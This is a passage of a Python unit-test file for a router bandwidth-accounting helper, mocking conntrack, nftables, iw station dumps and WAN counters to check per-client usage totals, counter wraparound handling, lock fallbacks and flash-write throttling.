        # Case 1: kernel 5.15 (< 5.16) -> never installs netdev egress, falls back silently to conntrack
        self.env['PILOT_KERNEL_RELEASE'] = '5.15.140'
        self.env['PILOT_NFT_STATEFUL'] = '1'
        res = self.run_helper('client-usage', '33:44:55:66:77:88')
        self.assertEqual(res.stderr.strip(), '')
        self.assertEqual(self.logged_commands('logger'), [])
        u = json.loads(res.stdout)
        self.assertEqual(u['source'], 'conntrack')
        self.assertEqual(u['scope'], 'internet')
        self.assertFalse((self.root / 'nft_pilot_usage.json').exists() and json.loads((self.root / 'nft_pilot_usage.json').read_text()).get('exists'))

        # Case 2: kernel 6.1 claims egress support, but nft add chain egress fails -> cleans up table cleanly and falls back without error
        self.env['PILOT_KERNEL_RELEASE'] = '6.1.80'
        self.env['MOCK_EGRESS_FAIL'] = '1'
        res2 = self.run_helper('client-usage', '33:44:55:66:77:88')
        self.assertEqual(res2.stderr.strip(), '')
        u2 = json.loads(res2.stdout)
        self.assertEqual(u2['source'], 'conntrack')
        self.assertEqual(u2['scope'], 'internet')
        st = json.loads((self.root / 'nft_pilot_usage.json').read_text())
        self.assertFalse(st['exists'])

    def test_part_b_conntrack_new_closed_ipv6_and_dnat_direction(self):
        self.env['TEST_NOW'] = '2026-10-23T12:00:00+00:00'
        self.env['PILOT_KERNEL_RELEASE'] = '6.6.15'
        self.env['PILOT_IS_MTK'] = '1'
        (self.root / 'uci.json').write_text(json.dumps({
            'firewall.@defaults[0]': 'defaults',
            'firewall.@defaults[0].flow_offloading': '1',
            'firewall.@defaults[0].flow_offloading_hw': '1',
        }))
        (self.root / 'nft_flowtables.txt').write_text(
            'table inet fw4 {\n\tflowtable ft {\n\t\thook ingress priority 0\n\t\tflags offload\n\t\tdevices = { "br-lan", "wan" }\n\t}\n}\n'
        )
        ct_acct = self.root / 'ct_acct'
        ct_acct.write_text('1\n')
        self.env['PILOT_CT_ACCT_FILE'] = str(ct_acct)
        shutil.rmtree(self.root / 'sys-net' / 'phy0-ap0', ignore_errors=True)
        (self.root / 'iw_station_dump.txt').write_text('')
        leases = self.root / 'dhcp.leases'
        leases.write_text('1700000000 33:44:55:66:77:88 198.51.100.30 apple-tv *\n')
        self.env['PILOT_DHCP_LEASES'] = str(leases)
        (self.root / 'ip-neigh').write_text(
            '198.51.100.30 dev br-lan lladdr 33:44:55:66:77:88 REACHABLE\n'
            '2001:db8:1::30 dev br-lan lladdr 33:44:55:66:77:88 REACHABLE\n'
        )
        # Flow 201: outbound SNAT (orig src=client, reply src=remote)
        # Flow 202: inbound DNAT (orig src=remote, reply src=client)
        # Flow 203: IPv6
        # Flow 204: LAN<->LAN (MUST be ignored!)
        (self.root / 'conntrack.txt').write_text(
            'ipv4 2 tcp 6 100 ESTABLISHED src=198.51.100.30 dst=93.184.216.34 sport=50000 dport=443 packets=1 bytes=100 src=93.184.216.34 dst=203.0.113.2 sport=443 dport=50000 packets=2 bytes=1000 [ASSURED] id=201\n'
            'ipv4 2 tcp 6 100 ESTABLISHED src=198.51.100.30 dst=198.51.100.40 sport=50001 dport=8080 packets=10 bytes=999999 src=198.51.100.40 dst=198.51.100.30 sport=8080 dport=50001 packets=10 bytes=999999 [ASSURED] id=204\n'
        )
        u0 = json.loads(self.run_helper('client-usage', '33:44:55:66:77:88').stdout)
        self.assertEqual(u0['source'], 'conntrack')
        self.assertEqual(u0['scope'], 'internet')
        self.assertEqual(u0['rx_total'], 0)
        self.assertEqual(u0['tx_total'], 0)

        # Tick 2: flow 201 grows (+2000 rx, +300 tx), DNAT flow 202 opens (orig=400 rx from WAN -> reply=150 tx from client),
        # IPv6 flow 203 opens (+5000 rx, +200 tx); MTK 2^32 outlier flow 205 MUST be filtered out!
        (self.root / 'proc' / 'uptime').write_text('1003.00 2000.00\n')
        self.env['TEST_NOW'] = '2026-10-23T12:00:03+00:00'
        (self.root / 'conntrack.txt').write_text(
            'ipv4 2 tcp 6 100 ESTABLISHED src=198.51.100.30 dst=93.184.216.34 sport=50000 dport=443 packets=2 bytes=400 src=93.184.216.34 dst=203.0.113.2 sport=443 dport=50000 packets=4 bytes=3000 [ASSURED] id=201\n'
            'ipv4 2 tcp 6 100 ESTABLISHED src=198.51.100.99 dst=203.0.113.2 sport=40000 dport=8443 packets=1 bytes=400 src=198.51.100.30 dst=198.51.100.99 sport=8443 dport=40000 packets=1 bytes=150 [ASSURED] id=202\n'
            'ipv6 10 udp 17 60 src=2001:db8:1::30 dst=2001:4860:4860::8888 sport=5353 dport=443 packets=1 bytes=200 src=2001:4860:4860::8888 dst=2001:db8:1::30 sport=443 dport=5353 packets=2 bytes=5000 [ASSURED] id=203\n'
            'ipv4 2 tcp 6 100 ESTABLISHED src=198.51.100.30 dst=1.1.1.1 sport=60000 dport=443 packets=1 bytes=4294967200 src=1.1.1.1 dst=203.0.113.2 sport=443 dport=60000 packets=1 bytes=4294967200 [ASSURED] id=205\n'
        )
        stats_out = self.run_helper('stats').stdout
        self.assertIn('dev_counter=33:44:55:66:77:88|', stats_out)
        self.assertIn('|CT\n', stats_out)
        self.assertIn('dev_meta=33:44:55:66:77:88|internet|0|none\n', stats_out)
        u1 = json.loads(self.run_helper('client-usage', '33:44:55:66:77:88').stdout)
        self.assertEqual(u1['rx_total'], 2000 + 400 + 5000)
        self.assertEqual(u1['tx_total'], 300 + 150 + 200)

        # Tick 3: flow 201 disappears (closed / missed bucket), then reappears next tick unchanged -> NO double count and NO loss!
        (self.root / 'proc' / 'uptime').write_text('1006.00 2000.00\n')
        (self.root / 'conntrack.txt').write_text(
            'ipv4 2 tcp 6 100 ESTABLISHED src=198.51.100.99 dst=203.0.113.2 sport=40000 dport=8443 packets=1 bytes=400 src=198.51.100.30 dst=198.51.100.99 sport=8443 dport=40000 packets=1 bytes=150 [ASSURED] id=202\n'
        )
        u2 = json.loads(self.run_helper('client-usage', '33:44:55:66:77:88').stdout)
        self.assertEqual(u2['rx_total'], 7400)

        (self.root / 'proc' / 'uptime').write_text('1009.00 2000.00\n')
        (self.root / 'conntrack.txt').write_text(
            'ipv4 2 tcp 6 100 ESTABLISHED src=198.51.100.30 dst=93.184.216.34 sport=50000 dport=443 packets=3 bytes=500 src=93.184.216.34 dst=203.0.113.2 sport=443 dport=50000 packets=5 bytes=3600 [ASSURED] id=201\n'
        )
        u3 = json.loads(self.run_helper('client-usage', '33:44:55:66:77:88').stdout)
        self.assertEqual(u3['rx_total'], 7400 + 600)
        self.assertEqual(u3['tx_total'], 650 + 100)

    def test_part_b_wan_reconciliation_threshold_cron_gap_and_lan_traffic(self):
        self.env['PILOT_KERNEL_RELEASE'] = '6.6.15'
        (self.root / 'uci.json').write_text(json.dumps({
            'firewall.@defaults[0]': 'defaults',
            'firewall.@defaults[0].flow_offloading': '1',
            'firewall.@defaults[0].flow_offloading_hw': '0',
        }))
        (self.root / 'nft_flowtables.txt').write_text(
            'table inet fw4 {\n\tflowtable ft {\n\t\thook ingress priority 0\n\t\tdevices = { "br-lan", "lan4", "wan" }\n\t}\n}\n'
        )
        shutil.rmtree(self.root / 'sys-net' / 'phy0-ap0', ignore_errors=True)
        (self.root / 'iw_station_dump.txt').write_text('')
        leases = self.root / 'dhcp.leases'
        leases.write_text('1700000000 33:44:55:66:77:88 198.51.100.30 tv *\n')
        self.env['PILOT_DHCP_LEASES'] = str(leases)
        ct_acct = self.root / 'ct_acct'
        ct_acct.write_text('0\n')
        self.env['PILOT_CT_ACCT_FILE'] = str(ct_acct)
        self.env['USAGE_TABLE'] = '1'
        wan_stats = self.root / 'sys-net' / 'wan' / 'statistics'
        wan_stats.mkdir(parents=True, exist_ok=True)
        (wan_stats / 'rx_bytes').write_text('1000000\n')
        (wan_stats / 'tx_bytes').write_text('100000\n')
        (self.root / 'ip_route.txt').write_text('default via 192.0.2.1 dev wan\n')
        self.env['USAGE_NFT_DN'] = 'ether daddr 33:44:55:66:77:88 counter packets 10 bytes 100000 comment "vol"'
        self.env['USAGE_NFT_UP'] = 'ether saddr 33:44:55:66:77:88 counter packets 5 bytes 10000 comment "vol"'

        # Tick 0 baseline (usage initializes netdev nft cache; reconciliation runs on active live windows)
        (self.root / 'proc' / 'uptime').write_text('1000.00 2000.00\n')
        self.run_helper('client-usage', '33:44:55:66:77:88', 'force')

        # Coarse cron gap (dt = 25s > 20s) even with huge WAN delta MUST NOT trigger mismatch
        (self.root / 'proc' / 'uptime').write_text('1025.00 2000.00\n')
        (wan_stats / 'rx_bytes').write_text('6000000\n')
        u_gap = json.loads(self.run_helper('client-usage', '33:44:55:66:77:88').stdout)
        self.assertEqual(u_gap['partial'], False)

        # LAN<->LAN excess traffic on netdev (client delta > WAN delta) MUST NOT trigger mismatch
        (self.root / 'proc' / 'uptime').write_text('1028.00 2000.00\n')
        (wan_stats / 'rx_bytes').write_text('9000000\n')
        self.env['USAGE_NFT_DN'] = 'ether daddr 33:44:55:66:77:88 counter packets 100 bytes 5000100000 comment "vol"'
        u_lan = json.loads(self.run_helper('client-usage', '33:44:55:66:77:88').stdout)
        self.assertEqual(u_lan['partial'], False)

        # Now two consecutive active windows (dt=3s, WAN >= 2 MiB) where netdev is < 65% of WAN:
        # Since ct_acct=0, helper marks partial=True with accuracy_reason='conntrack_acct_disabled'.
        (self.root / 'proc' / 'uptime').write_text('1031.00 2000.00\n')
        (wan_stats / 'rx_bytes').write_text('13000000\n')
        self.env['USAGE_NFT_DN'] = 'ether daddr 33:44:55:66:77:88 counter packets 101 bytes 5000200000 comment "vol"'
        self.run_helper('client-usage', '33:44:55:66:77:88')  # streak 1

        (self.root / 'proc' / 'uptime').write_text('1034.00 2000.00\n')
        (wan_stats / 'rx_bytes').write_text('17000000\n')
        self.env['USAGE_NFT_DN'] = 'ether daddr 33:44:55:66:77:88 counter packets 102 bytes 5000300000 comment "vol"'
        u_bad = json.loads(self.run_helper('client-usage', '33:44:55:66:77:88').stdout)  # streak 2 -> partial
        s2 = self.run_helper('stats').stdout
        self.assertIn('dev_meta=33:44:55:66:77:88|all|1|conntrack_acct_disabled\n', s2)
        self.assertEqual(u_bad['partial'], True)
        self.assertEqual(u_bad['accuracy_reason'], 'conntrack_acct_disabled')

    def test_part_b_flock_shared_lock_and_wan_escalates_to_conntrack(self):
        import fcntl
        lock_path = self.root / 'pilot-usage.lock'
        with lock_path.open('w') as lf:
            fcntl.flock(lf.fileno(), fcntl.LOCK_EX | fcntl.LOCK_NB)
            blocked = self.run_helper('client-usage', '33:44:55:66:77:88', ok=False)
            self.assertNotEqual(blocked.returncode, 0)
            self.assertIn('lock busy', blocked.stderr)
            fcntl.flock(lf.fileno(), fcntl.LOCK_UN)

        # Now verify WAN mismatch escalates from netdev -> conntrack when ct_acct=1
        self.env['PILOT_KERNEL_RELEASE'] = '6.6.15'
        (self.root / 'uci.json').write_text(json.dumps({
            'firewall.@defaults[0]': 'defaults',
            'firewall.@defaults[0].flow_offloading': '1',
            'firewall.@defaults[0].flow_offloading_hw': '0',
        }))
        (self.root / 'nft_flowtables.txt').write_text(
            'table inet fw4 {\n\tflowtable ft {\n\t\thook ingress priority 0\n\t\tdevices = { "br-lan", "lan4", "wan" }\n\t}\n}\n'
        )
        shutil.rmtree(self.root / 'sys-net' / 'phy0-ap0', ignore_errors=True)
        (self.root / 'iw_station_dump.txt').write_text('')
        leases = self.root / 'dhcp.leases'
        leases.write_text('1700000000 33:44:55:66:77:88 198.51.100.30 tv *\n')
        self.env['PILOT_DHCP_LEASES'] = str(leases)
        ct_acct = self.root / 'ct_acct'
        ct_acct.write_text('1\n')
        self.env['PILOT_CT_ACCT_FILE'] = str(ct_acct)
        (self.root / 'ip-neigh').write_text('198.51.100.30 dev br-lan lladdr 33:44:55:66:77:88 REACHABLE\n')
        (self.root / 'conntrack.txt').write_text(
            'ipv4 2 tcp 6 100 ESTABLISHED src=198.51.100.30 dst=93.184.216.34 sport=50000 dport=443 packets=1 bytes=100 src=93.184.216.34 dst=203.0.113.2 sport=443 dport=50000 packets=2 bytes=500 [ASSURED] id=301\n'
        )
        self.env['USAGE_TABLE'] = '1'
        wan_stats = self.root / 'sys-net' / 'wan' / 'statistics'
        wan_stats.mkdir(parents=True, exist_ok=True)
        (wan_stats / 'rx_bytes').write_text('1000000\n')
        (wan_stats / 'tx_bytes').write_text('100000\n')
        (self.root / 'ip_route.txt').write_text('default via 192.0.2.1 dev wan\n')
        self.env['USAGE_NFT_DN'] = 'ether daddr 33:44:55:66:77:88 counter packets 10 bytes 100000 comment "vol"'
        self.env['USAGE_NFT_UP'] = 'ether saddr 33:44:55:66:77:88 counter packets 5 bytes 10000 comment "vol"'

        (self.root / 'proc' / 'uptime').write_text('1000.00 2000.00\n')
        self.run_helper('stats')
        (self.root / 'proc' / 'uptime').write_text('1003.00 2000.00\n')
        (wan_stats / 'rx_bytes').write_text('5000000\n')
        self.run_helper('stats')  # streak 1
        (self.root / 'proc' / 'uptime').write_text('1006.00 2000.00\n')
        (wan_stats / 'rx_bytes').write_text('9000000\n')
        self.run_helper('stats')  # streak 2 -> tier_override=ct saved in pilot-usage-wan

        wan_txt = (self.root / 'pilot-usage-wan').read_text()
        self.assertTrue(wan_txt.startswith('ct\t0\t\t0\t'))
        (self.root / 'proc' / 'uptime').write_text('1009.00 2000.00\n')
        (self.root / 'conntrack.txt').write_text(
            'ipv4 2 tcp 6 100 ESTABLISHED src=198.51.100.30 dst=93.184.216.34 sport=50000 dport=443 packets=2 bytes=200 src=93.184.216.34 dst=203.0.113.2 sport=443 dport=50000 packets=5 bytes=4500 [ASSURED] id=301\n'
        )
        u_esc = json.loads(self.run_helper('client-usage', '33:44:55:66:77:88').stdout)
        self.assertEqual(u_esc['source'], 'conntrack')
        self.assertEqual(u_esc['scope'], 'internet')

    def test_part_b_use_wifi_stays_on_iw_when_tier_override_ct(self):
        self.env['PILOT_KERNEL_RELEASE'] = '6.6.15'
        (self.root / 'pilot-usage-wan').write_text('ct\t0\t\t0\t0\t0\t1000000\t100000\t1000.00\n')
        ct_acct = self.root / 'ct_acct'
        ct_acct.write_text('1\n')
        self.env['PILOT_CT_ACCT_FILE'] = str(ct_acct)
        leases = self.root / 'dhcp.leases'
        leases.write_text(
            '1700000000 aa:bb:cc:dd:ee:01 198.51.100.20 phone *\n'
            '1700000000 33:44:55:66:77:88 198.51.100.30 switch-tv *\n'
        )
        self.env['PILOT_DHCP_LEASES'] = str(leases)
        (self.root / 'ip-neigh').write_text(
            '198.51.100.20 dev br-lan lladdr aa:bb:cc:dd:ee:01 REACHABLE\n'
            '198.51.100.30 dev br-lan lladdr 33:44:55:66:77:88 REACHABLE\n'
        )
        (self.root / 'conntrack.txt').write_text(
            'ipv4 2 tcp 6 100 ESTABLISHED src=198.51.100.30 dst=93.184.216.34 sport=50000 dport=443 packets=1 bytes=100 src=93.184.216.34 dst=203.0.113.2 sport=443 dport=50000 packets=2 bytes=5000 [ASSURED] id=401\n'
        )
        (self.root / 'iw_station_dump.txt').write_text(
            "Station aa:bb:cc:dd:ee:01 (on phy0-ap0)\n\trx bytes: 1200\n\ttx bytes: 95000\n"
        )
        stats_out = self.run_helper('stats').stdout
        # Wi-Fi without NSS/WED stays on W (all), while switch-tv escalates to CT (internet).
        self.assertIn('dev_counter=aa:bb:cc:dd:ee:01|95000|1200|W\n', stats_out)
        self.assertIn('dev_meta=aa:bb:cc:dd:ee:01|all|0|none\n', stats_out)
        self.assertIn('dev_meta=33:44:55:66:77:88|internet|0|none\n', stats_out)
        u_wifi = json.loads(self.run_helper('client-usage', 'aa:bb:cc:dd:ee:01').stdout)
        self.assertEqual(u_wifi['source'], 'wifi')
        self.assertEqual(u_wifi['scope'], 'all')

    def test_part_b_sfe_shortcut_fe_prefers_netdev_over_conntrack(self):
        self.env['PILOT_KERNEL_RELEASE'] = '6.6.15'
        self.env['PILOT_SFE_ACTIVE'] = '1'
        self.env['USAGE_TABLE'] = '1'
        self.env['USAGE_NFT_DN'] = 'ether daddr 33:44:55:66:77:88 counter packets 10 bytes 80000 comment "vol"'
        self.env['USAGE_NFT_UP'] = 'ether saddr 33:44:55:66:77:88 counter packets 5 bytes 12000 comment "vol"'
        ct_acct = self.root / 'ct_acct'
        ct_acct.write_text('1\n')
        self.env['PILOT_CT_ACCT_FILE'] = str(ct_acct)
        shutil.rmtree(self.root / 'sys-net' / 'phy0-ap0', ignore_errors=True)
        (self.root / 'iw_station_dump.txt').write_text('')
        leases = self.root / 'dhcp.leases'
        leases.write_text('1700000000 33:44:55:66:77:88 198.51.100.30 tv *\n')
        self.env['PILOT_DHCP_LEASES'] = str(leases)
        u_sfe = json.loads(self.run_helper('client-usage', '33:44:55:66:77:88').stdout)
        self.assertEqual(u_sfe['source'], 'netdev')
        self.assertEqual(u_sfe['scope'], 'all')

    def test_cpu_usage_platform_and_nft_cache_in_stats_rates_and_nss_20s_ct(self):
        self.env['TEST_NOW'] = '2026-10-23T12:00:00+00:00'
        self.env['PILOT_NFT_STATEFUL'] = '1'
        self.env['PILOT_KERNEL_RELEASE'] = '6.6.15'
        (self.root / 'uci.json').write_text(json.dumps({
            'firewall.@defaults[0]': 'defaults',
            'firewall.@defaults[0].flow_offloading': '1',
            'firewall.@defaults[0].flow_offloading_hw': '0',
        }))
        (self.root / 'nft_flowtables.txt').write_text(
            'table inet fw4 {\n\tflowtable ft {\n\t\thook ingress priority 0\n\t\tdevices = { "br-lan", "wan" }\n\t}\n}\n'
        )
        leases = self.root / 'dhcp.leases'
        leases.write_text('1700000000 33:44:55:66:77:88 198.51.100.30 tv *\n')
        self.env['PILOT_DHCP_LEASES'] = str(leases)
        shutil.rmtree(self.root / 'sys-net' / 'phy0-ap0', ignore_errors=True)
        (self.root / 'iw_station_dump.txt').write_text('')

        # Warm caches in usage mode
        self.run_helper('client-usage', '33:44:55:66:77:88')
        self.assertTrue(any('flowtables' in c for c in self.logged_commands('nft')))

        # In stats and rates (even across >60s), nft MUST NOT be invoked (reads only from cache)
        (self.root / 'commands.jsonl').unlink(missing_ok=True)
        self.env['TEST_NOW'] = '2026-10-23T12:00:10+00:00'
        self.run_helper('stats')
        self.run_helper('client-rates')
        self.env['TEST_NOW'] = '2026-10-23T12:01:15+00:00'
        self.run_helper('stats')
        self.assertEqual(self.logged_commands('nft'), [])

        # Usage refreshes cache at >=60s WITHOUT rebuilding rules (<300s), then hits cache at +30s
        self.env['TEST_NOW'] = '2026-10-23T12:02:20+00:00'
        self.run_helper('client-usage', '33:44:55:66:77:88')
        nft_refresh = self.logged_commands('nft')
        self.assertTrue(any(c[:2] == ['list', 'flowtables'] for c in nft_refresh))
        self.assertFalse(any(c[:2] == ['add', 'rule'] for c in nft_refresh))
        self.assertFalse(any(c[:2] == ['delete', 'table'] for c in nft_refresh))

        (self.root / 'commands.jsonl').unlink(missing_ok=True)
        self.env['TEST_NOW'] = '2026-10-23T12:02:50+00:00'
        self.run_helper('client-usage', '33:44:55:66:77:88')
        self.assertEqual(self.logged_commands('nft'), [])

        # NSS/WED without ct-tier clients throttles conntrack to max once per 20s
        nss_file = self.root / 'nss_offload'
        nss_file.write_text('Y\n')
        self.env['PILOT_NSS_OFFLOAD'] = str(nss_file)
        ct_acct = self.root / 'ct_acct'
        ct_acct.write_text('1\n')
        self.env['PILOT_CT_ACCT_FILE'] = str(ct_acct)
        (self.root / 'conntrack.txt').write_text('')
        (self.root / 'commands.jsonl').unlink(missing_ok=True)
        self.env['TEST_NOW'] = '2026-10-23T12:04:00+00:00'
        self.run_helper('stats')
        self.assertEqual(len(self.logged_commands('conntrack')), 1)
        (self.root / 'commands.jsonl').unlink(missing_ok=True)
        self.env['TEST_NOW'] = '2026-10-23T12:04:05+00:00'
        self.run_helper('stats')
        self.assertEqual(len(self.logged_commands('conntrack')), 0)
        self.env['TEST_NOW'] = '2026-10-23T12:04:21+00:00'
        self.run_helper('stats')
        self.assertEqual(len(self.logged_commands('conntrack')), 1)

    def test_flash_no_force_skip_throttle_and_schema_ver_preserved(self):
        self.env['TEST_NOW'] = '2026-10-23T12:00:00+00:00'
        (self.root / 'sys-net' / 'phy0-ap0').mkdir(parents=True, exist_ok=True)
        sta_file = self.root / 'iw_station_dump.txt'
        sta_file.write_text("Station aa:bb:cc:dd:ee:ff (on phy0-ap0)\n\trx bytes: 100\n\ttx bytes: 1000\n")
        usage_dir = self.router / 'client-usage'

        # Without force: NEVER writes flash files
        u0 = json.loads(self.run_helper('client-usage', 'aa:bb:cc:dd:ee:ff').stdout)
        self.assertEqual(u0['rx_total'], 1000)
        self.assertFalse((usage_dir / 'daily.tsv').exists())
        self.assertFalse((usage_dir / 'snaps.tsv').exists())
        self.assertFalse((usage_dir / 'schema.ver').exists())

        # With force (first flush): writes snaps/daily/monthly/ports and schema.ver=2
        sta_file.write_text("Station aa:bb:cc:dd:ee:ff (on phy0-ap0)\n\trx bytes: 200\n\ttx bytes: 3000\n")
        u1 = json.loads(self.run_helper('client-usage', 'aa:bb:cc:dd:ee:ff', 'force').stdout)
        self.assertEqual(u1['rx_total'], 3000)
        self.assertTrue((usage_dir / 'daily.tsv').exists())
        self.assertTrue((usage_dir / 'snaps.tsv').exists())
        schema_p = usage_dir / 'schema.ver'
        self.assertEqual(schema_p.read_text().strip(), '2')
        schema_ino = schema_p.stat().st_ino
        snaps_mtime = (usage_dir / 'snaps.tsv').stat().st_mtime_ns
        snaps_before = (usage_dir / 'snaps.tsv').read_text()

        # Second force within 60s: throttled (flash NOT rewritten), JSON still shows updated RAM bytes
        self.env['TEST_NOW'] = '2026-10-23T12:00:20+00:00'
        sta_file.write_text("Station aa:bb:cc:dd:ee:ff (on phy0-ap0)\n\trx bytes: 500\n\ttx bytes: 7000\n")
        u2 = json.loads(self.run_helper('client-usage', 'aa:bb:cc:dd:ee:ff', 'force').stdout)
        self.assertEqual(u2['rx_total'], 7000)
        self.assertEqual((usage_dir / 'snaps.tsv').read_text(), snaps_before)
        self.assertEqual((usage_dir / 'snaps.tsv').stat().st_mtime_ns, snaps_mtime)

        # Third force >= 60s later: flushes snaps/daily, while schema.ver inode stays untouched (already 2)
        self.env['TEST_NOW'] = '2026-10-23T12:01:05+00:00'
        sta_file.write_text("Station aa:bb:cc:dd:ee:ff (on phy0-ap0)\n\trx bytes: 900\n\ttx bytes: 9000\n")
        u3 = json.loads(self.run_helper('client-usage', 'aa:bb:cc:dd:ee:ff', 'force').stdout)
        self.assertEqual(u3['rx_total'], 9000)
        self.assertNotEqual((usage_dir / 'snaps.tsv').read_text(), snaps_before)
        self.assertEqual(schema_p.stat().st_ino, schema_ino)

    def test_lock_busy_ram_fallback_under_half_second_and_skips_wan_reconcile(self):
        import fcntl
        self.env['TEST_NOW'] = '2026-10-23T12:00:00+00:00'
        (self.root / 'sys-net' / 'phy0-ap0').mkdir(parents=True, exist_ok=True)
        wan_stats = self.root / 'sys-net' / 'wan' / 'statistics'
        wan_stats.mkdir(parents=True, exist_ok=True)
        (wan_stats / 'rx_bytes').write_text('1000000\n')
        (wan_stats / 'tx_bytes').write_text('100000\n')
        (self.root / 'ip_route.txt').write_text('default via 192.0.2.1 dev wan\n')
        sta_file = self.root / 'iw_station_dump.txt'
        sta_file.write_text("Station aa:bb:cc:dd:ee:ff (on phy0-ap0)\n\trx bytes: 1000\n\ttx bytes: 10000\n\tconnected time: 100 seconds\n")

        (self.root / 'proc' / 'uptime').write_text('1000.00 2000.00\n')
        self.run_helper('stats')
        self.env['TEST_NOW'] = '2026-10-23T12:00:03+00:00'
        (self.root / 'proc' / 'uptime').write_text('1003.00 2000.00\n')
        (wan_stats / 'rx_bytes').write_text('1300000\n')
        sta_file.write_text("Station aa:bb:cc:dd:ee:ff (on phy0-ap0)\n\trx bytes: 4000\n\ttx bytes: 310000\n\tconnected time: 103 seconds\n")
        self.run_helper('stats')
        wan_state_before = (self.root / 'pilot-usage-wan').read_text()

        # Hold lock and inject a huge fresh WAN jump; busy fallback must succeed cleanly in <=1.5s,
        # return RAM rates without 0-dip, and NEVER pollute WAN_STATE acc_wan/acc_cli!
        lock_path = self.root / 'pilot-usage.lock'
        with lock_path.open('w') as lf:
            fcntl.flock(lf.fileno(), fcntl.LOCK_EX | fcntl.LOCK_NB)
            self.env['TEST_NOW'] = '2026-10-23T12:00:06+00:00'
            (self.root / 'proc' / 'uptime').write_text('1006.00 2000.00\n')
            (wan_stats / 'rx_bytes').write_text('9300000\n')
            t0 = time.monotonic()
            st_res = self.run_helper('stats')
            elapsed = time.monotonic() - t0
            self.assertLess(elapsed, 1.5)
            self.assertIn('dev_cached=1\n', st_res.stdout)
            self.assertIn('if_wan_rx=9300000\n', st_res.stdout)
            self.assertIn('dev_rate=aa:bb:cc:dd:ee:ff|100000.0|1000.0|W\n', st_res.stdout)

            rt = json.loads(self.run_helper('client-rates').stdout)
            self.assertTrue(rt.get('cached'))
            r0 = next(r for r in rt['rates'] if r['mac'] == 'aa:bb:cc:dd:ee:ff')
            self.assertEqual(r0['rx_rate'], 100000.0)
            self.assertEqual((self.root / 'pilot-usage-wan').read_text(), wan_state_before)
            fcntl.flock(lf.fileno(), fcntl.LOCK_UN)

    def test_wraparound_vs_reconnect_reset_and_ct_hysteresis_reset(self):
        self.env['TEST_NOW'] = '2026-10-23T12:00:00+00:00'
        (self.root / 'sys-net' / 'phy0-ap0').mkdir(parents=True, exist_ok=True)
        wan_stats = self.root / 'sys-net' / 'wan' / 'statistics'
        wan_stats.mkdir(parents=True, exist_ok=True)
        (wan_stats / 'rx_bytes').write_text('1000000\n')
        (wan_stats / 'tx_bytes').write_text('100000\n')
        (self.root / 'ip_route.txt').write_text('default via 192.0.2.1 dev wan\n')
        sta_file = self.root / 'iw_station_dump.txt'

        # Case 1: True 32-bit wrap (>8 MB in 3s: 37.5 MB across 2^32) while connected time keeps rising
        before_wrap = (1 << 32) - 20_000_000
        (self.root / 'proc' / 'uptime').write_text('1000.00 2000.00\n')
        sta_file.write_text(f"Station aa:bb:cc:dd:ee:ff (on phy0-ap0)\n\trx bytes: 1000\n\ttx bytes: {before_wrap}\n\ttx bitrate: 866.7 MBit/s\n\tconnected time: 500 seconds\n")
        u0_wrap = json.loads(self.run_helper('client-usage', 'aa:bb:cc:dd:ee:ff', 'force').stdout)['rx_total']

        (self.root / 'proc' / 'uptime').write_text('1003.00 2000.00\n')
        self.env['TEST_NOW'] = '2026-10-23T12:00:03+00:00'
        (wan_stats / 'rx_bytes').write_text('38500000\n')
        sta_file.write_text("Station aa:bb:cc:dd:ee:ff (on phy0-ap0)\n\trx bytes: 2000\n\ttx bytes: 17500000\n\ttx bitrate: 866.7 MBit/s\n\tconnected time: 503 seconds\n")
        rt_wrap = json.loads(self.run_helper('client-rates').stdout)
        w_wrap = next(r for r in rt_wrap['rates'] if r['mac'] == 'aa:bb:cc:dd:ee:ff')
        self.assertEqual(w_wrap['rx_rate'], 12_500_000.0)
        u_wrap = json.loads(self.run_helper('client-usage', 'aa:bb:cc:dd:ee:ff').stdout)
        self.assertEqual(u_wrap['rx_total'] - u0_wrap, 37_500_000)
        wan_after_wrap = (self.root / 'pilot-usage-wan').read_text().split('\t')
        self.assertEqual(wan_after_wrap[0], '')
        self.assertEqual(wan_after_wrap[3], '0')

        # Case 2: Station reconnect reset (prev near 2^32, connected time drops 500 -> 2) MUST NOT wrap!
        (self.root / 'pilot-usage-ram').unlink(missing_ok=True)
        (self.root / 'pilot-usage-wan').unlink(missing_ok=True)
        (self.root / 'proc' / 'uptime').write_text('2000.00 2000.00\n')
        sta_file.write_text(f"Station aa:bb:cc:dd:ee:ff (on phy0-ap0)\n\trx bytes: 5000\n\ttx bytes: {(1 << 32) - 5_000_000}\n\ttx bitrate: 866.7 MBit/s\n\tconnected time: 500 seconds\n")
        self.run_helper('client-usage', 'aa:bb:cc:dd:ee:ff', 'force')
        u_pre_reset = json.loads(self.run_helper('client-usage', 'aa:bb:cc:dd:ee:ff').stdout)['rx_total']

        (self.root / 'proc' / 'uptime').write_text('2003.00 2000.00\n')
        self.env['TEST_NOW'] = '2026-10-23T12:10:03+00:00'
        sta_file.write_text("Station aa:bb:cc:dd:ee:ff (on phy0-ap0)\n\trx bytes: 500\n\ttx bytes: 100000\n\ttx bitrate: 866.7 MBit/s\n\tconnected time: 2 seconds\n")
        rt_rst = json.loads(self.run_helper('client-rates').stdout)
        w_rst = next(r for r in rt_rst['rates'] if r['mac'] == 'aa:bb:cc:dd:ee:ff')
        self.assertEqual(w_rst['rx_rate'], 0.0)
        u_rst = json.loads(self.run_helper('client-usage', 'aa:bb:cc:dd:ee:ff').stdout)
        self.assertEqual(u_rst['rx_total'], u_pre_reset + 100_000)

        # Case 3: Station disappeared for one tick, then reappears with small counter -> no wrap
        (self.root / 'proc' / 'uptime').write_text('2006.00 2000.00\n')
        sta_file.write_text('')
        self.run_helper('stats')
        (self.root / 'proc' / 'uptime').write_text('2009.00 2000.00\n')
        sta_file.write_text("Station aa:bb:cc:dd:ee:ff (on phy0-ap0)\n\trx bytes: 200\n\ttx bytes: 50000\n\tconnected time: 1 seconds\n")
        rt_back = json.loads(self.run_helper('client-rates').stdout)
        w_back = next(r for r in rt_back['rates'] if r['mac'] == 'aa:bb:cc:dd:ee:ff')
        self.assertEqual(w_back['rx_rate'], 0.0)

        # Case 4: tier_override=ct hysteresis reset (70% does NOT reset; 3 windows >= 75% reset)
        (self.root / 'pilot-usage-ram').unlink(missing_ok=True)
        (self.root / 'pilot-usage-wan').write_text('ct\t0\t\t0\t0\t0\t1000000\t100000\t3000.00\t0\n')
        self.env['PILOT_KERNEL_RELEASE'] = '6.6.15'
        ct_acct = self.root / 'ct_acct'
        ct_acct.write_text('1\n')
        self.env['PILOT_CT_ACCT_FILE'] = str(ct_acct)
        (self.root / 'conntrack.txt').write_text('')
